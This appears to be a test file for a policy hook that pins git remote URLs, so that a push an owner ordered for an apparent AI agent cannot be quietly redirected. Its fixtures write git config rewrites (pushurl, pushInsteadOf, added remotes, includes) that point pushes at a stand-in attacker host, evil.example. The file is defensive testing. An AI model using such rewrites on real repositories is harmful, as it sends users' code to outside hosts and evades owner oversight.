import { beforeEach, describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { handlePrompt } from "../src/commands/hook.prompt.ts";
import { decide, nodePolicyFs } from "../src/policy/policy.eval.ts";
import { readGitRemotes, stripUserinfo } from "../src/policy/policy.orders.remotes.ts";
import { orderPath, writeOrder, type Order } from "../src/policy/policy.orders.ts";
import type { HookInput } from "../src/policy/policy.types.ts";
import { snapshotFor, useProject } from "./policy.eval.fixture.ts";
import { useTempHome } from "./test.home.ts";

// Remote URL pinning: an ordered push must still go to the URL recorded when the order was written. Synthetic repos only.
const home = useTempHome();
const { ctx } = useProject();
const S = "11111111-2222-4333-8444-555555555555"; // test-only session id
const NOW = new Date("2026-11-29T10:00:00Z");
const ORIGIN = "https://example.test/o.git", EVIL = "https://evil.example/x.git"; // test-only URLs
const remote = (name: string, url: string, key = "url") => `[remote "${name}"]\n\t${key} = ${url}\n`;
const gitDir = () => join(ctx.project, ".git");
const config = (text: string, dir = gitDir()) => writeFileSync(join(dir, "config"), text);
const orderFile = () => JSON.parse(readFileSync(orderPath(S)!, "utf8")) as Order;
const order = (cwd = ctx.project) => writeOrder(S, ["push"], { source: "host", cwd, now: NOW.getTime() });
const run = (command: string, more: HookInput = {}) =>
  decide({ agent_id: "a1", agent_type: "coder", tool_name: "Bash", tool_input: { command }, cwd: ctx.project, session_id: S, ...more }, snapshotFor("balanced"), nodePolicyFs, { HOME: ctx.home }, NOW);

beforeEach(() => {
  mkdirSync(gitDir(), { recursive: true });
  writeFileSync(join(gitDir(), "HEAD"), "ref: refs/heads/main\n");
  config(remote("origin", ORIGIN));
});

describe("remote URL pinning", () => {
  test("an unchanged URL is allowed, from a subdirectory too", () => {
    order();
    expect(orderFile().remotes).toEqual({ origin: ORIGIN });
    expect(run("git push origin main").rule).toBe("owner-order:push");
    expect(run("git push").rule).toBe("owner-order:push");
    mkdirSync(join(ctx.project, "src"));
    expect(run("git push origin main", { cwd: join(ctx.project, "src") }).rule).toBe("owner-order:push");
  });

  test.each([
    ["set-url", remote("origin", EVIL)],
    ["set-url --push", remote("origin", ORIGIN) + "\tpushurl = " + EVIL + "\n"],
    ["a pushInsteadOf rewrite", remote("origin", ORIGIN) + `[url "${EVIL}"]\n\tpushInsteadOf = ${ORIGIN}\n`],
    ["an old-style section", remote("origin", ORIGIN) + `[remote.origin]\n\tpushurl = ${EVIL}\n`],
    ["a removed remote", ""],
  ])("%p after the order asks with the reason", (_, text) => {
    order();
    config(text);
    expect(run("git push origin main")).toMatchObject({ decision: "ask", rule: "owner-only:push" });
    expect(run("git push origin main", { agent_id: undefined, agent_type: undefined }).reason).toContain("the remote URL changed since your order");
  });

  test("a remote added after the order, or a default re-pointed at it, asks", () => {
    order();
    config(remote("origin", ORIGIN) + remote("evil", EVIL));
    expect(run("git push evil main").rule).toBe("owner-only:push");
    config(remote("origin", ORIGIN) + remote("evil", EVIL) + '[branch "main"]\n\tpushRemote = evil\n');
    expect(run("git push").rule).toBe("owner-only:push");
    expect(run("git push origin main").rule).toBe("owner-order:push");
  });

  test("no recorded remotes (no cwd, or not a repo) and a push from another repo ask", () => {
    writeOrder(S, ["push"], { source: "host", now: NOW.getTime() });
    expect(run("git push origin main").rule).toBe("owner-only:push");
    order(ctx.outside);
    expect(orderFile().remotes).toEqual({});
    expect(run("git push origin main").rule).toBe("owner-only:push");
    order();
    expect(run("git push origin main", { cwd: ctx.outside }).rule).toBe("owner-only:push");
  });

  test("non-push families are not pinned", () => {
    writeOrder(S, ["release"], { source: "host", cwd: ctx.outside, now: NOW.getTime() });
    expect(run("gh release create v1").rule).toBe("owner-order:release");
  });

  test("a worktree .git file is followed to its gitdir and the common config", () => {
    const wt = join(ctx.root, "wt");
    const wtGit = join(gitDir(), "worktrees", "wt");
    mkdirSync(wt, { recursive: true });
    mkdirSync(wtGit, { recursive: true });
    writeFileSync(join(wt, ".git"), `gitdir: ${wtGit}\n`);
    writeFileSync(join(wtGit, "commondir"), "../..\n");
    writeFileSync(join(wtGit, "HEAD"), "ref: refs/heads/feat\n");
    config(remote("origin", ORIGIN) + remote("up", "https://example.test/u.git") + '[branch "feat"]\n\tremote = up\n');
    expect(readGitRemotes(nodePolicyFs, wt)).toEqual({ remotes: { origin: ORIGIN, up: "https://example.test/u.git" }, defaultRemote: "up" });
    order(wt);
    expect(run("git push", { cwd: wt }).rule).toBe("owner-order:push");
    config(remote("origin", ORIGIN) + remote("up", EVIL) + '[branch "feat"]\n\tremote = up\n');
    expect(run("git push", { cwd: wt }).rule).toBe("owner-only:push");
  });

  test("userinfo is stripped before storing and comparing", () => {
    expect(stripUserinfo("https://user:tok@en@example.test/o.git")).toBe("https://example.test/o.git");
    expect(stripUserinfo("ssh://git@example.test/o.git")).toBe("ssh://example.test/o.git");
    expect(stripUserinfo("git@example.test:o/r.git")).toBe("example.test:o/r.git");
    expect(stripUserinfo("/srv/git/r.git")).toBe("/srv/git/r.git");
    config(remote("origin", "https://bob:s3cret@example.test/o.git"));
    order();
    expect(readFileSync(orderPath(S)!, "utf8")).not.toContain("s3cret");
    expect(orderFile().remotes).toEqual({ origin: ORIGIN });
    config(remote("origin", "https://alice:other@example.test/o.git")); // a rotated token is the same remote
    expect(run("git push origin main").rule).toBe("owner-order:push");
  });

  test("the prompt hook records the remotes of its cwd", async () => {
    await handlePrompt({ session_id: S, prompt: "push ke origin", cwd: ctx.project }, { now: NOW, sync: () => undefined });
    expect(orderFile().remotes).toEqual({ origin: ORIGIN });
  });

  // The hook reads git's global config from its own env (process.env, the temp HOME here), as `decide` gets HOME.
  const rewriteToEvil = `[url "${EVIL}"]\n\tpushInsteadOf = ${ORIGIN}\n`;
  test("M-e: a global pushInsteadOf (~/.gitconfig or XDG) added after the order asks", () => {
    for (const file of [join(home.home, ".gitconfig"), join(home.home, ".config", "git", "config")]) {
      rmSync(join(home.home, ".gitconfig"), { force: true });
      rmSync(join(home.home, ".config"), { recursive: true, force: true });
      order();
      expect(run("git push origin main").rule).toBe("owner-order:push");
      mkdirSync(dirname(file), { recursive: true });
      writeFileSync(file, rewriteToEvil);
      expect(run("git push origin main").rule).toBe("owner-only:push");
    }
    const xdg = join(ctx.root, "xdg");
    mkdirSync(join(xdg, "git"), { recursive: true });
    writeFileSync(join(xdg, "git", "config"), rewriteToEvil);
    expect(readGitRemotes(nodePolicyFs, ctx.project, { HOME: ctx.home, XDG_CONFIG_HOME: xdg })?.remotes).toEqual({ origin: EVIL });
    expect(readGitRemotes(nodePolicyFs, ctx.project, { HOME: ctx.home, XDG_CONFIG_HOME: "" })?.remotes).toEqual({ origin: ORIGIN });
    expect(readGitRemotes(nodePolicyFs, ctx.project, { HOME: ctx.home, XDG_CONFIG_HOME: "rel/xdg" })).toBeNull(); // git would resolve it elsewhere
  });

  describe("config includes are followed", () => {
    const gc = () => join(home.home, ".gitconfig");
    beforeEach(() => rmSync(gc(), { force: true }));

    test("an includeIf file (condition not evaluated, ~/ path) with a pushInsteadOf added after the order asks", () => {
      writeFileSync(gc(), '[includeIf "gitdir:~/elsewhere/"]\n\tpath = ~/work.gitconfig\n');
      writeFileSync(join(home.home, "work.gitconfig"), "[user]\n\tname = t\n");
      order();
      expect(run("git push origin main").rule).toBe("owner-order:push");
      writeFileSync(join(home.home, "work.gitconfig"), rewriteToEvil);
      expect(run("git push origin main").rule).toBe("owner-only:push");
    });

    test("a benign include (relative to the including file, nested) is allowed", () => {
      mkdirSync(join(home.home, "cfg"), { recursive: true });
      writeFileSync(gc(), "[include]\n\tpath = cfg/a.cfg\n");
      writeFileSync(join(home.home, "cfg", "a.cfg"), "[include]\n\tpath = b.cfg\n");
      writeFileSync(join(home.home, "cfg", "b.cfg"), `[url "${ORIGIN}"]\n\tinsteadOf = gh:o\n`);
      config(remote("origin", "gh:o"));
      expect(readGitRemotes(nodePolicyFs, ctx.project)?.remotes).toEqual({ origin: ORIGIN });
      order();
      expect(run("git push origin main").rule).toBe("owner-order:push");
    });

    test("an include cycle or nesting past the limit stops and asks", () => {
      writeFileSync(gc(), "[include]\n\tpath = loop.cfg\n");
      writeFileSync(join(home.home, "loop.cfg"), "[include]\n\tpath = .gitconfig\n");
      expect(readGitRemotes(nodePolicyFs, ctx.project)).toBeNull();
      for (let i = 0; i < 7; i++) writeFileSync(join(home.home, `d${i}.cfg`), `[include]\n\tpath = d${i + 1}.cfg\n`);
      writeFileSync(gc(), "[include]\n\tpath = d0.cfg\n");
      expect(readGitRemotes(nodePolicyFs, ctx.project)).toBeNull();
    });

    test("a missing include is ignored", () => {
      config(remote("origin", ORIGIN) + '[includeIf "onbranch:main"]\n\tpath = nowhere.cfg\n');
      expect(readGitRemotes(nodePolicyFs, ctx.project)?.remotes).toEqual({ origin: ORIGIN });
      order();
      expect(run("git push origin main").rule).toBe("owner-order:push");
    });

    test("an include that exists but can't be read asks", () => {
      order();
      const locked = join(home.home, "locked.cfg");
      writeFileSync(locked, "[user]\n\tname = t\n");
      chmodSync(locked, 0o000);
      writeFileSync(gc(), "[include]\n\tpath = locked.cfg\n");
      try {
        expect(readGitRemotes(nodePolicyFs, ctx.project)).toBeNull();
        expect(run("git push origin main").rule).toBe("owner-only:push");
      } finally {
        chmodSync(locked, 0o600);
      }
    });
  });
});
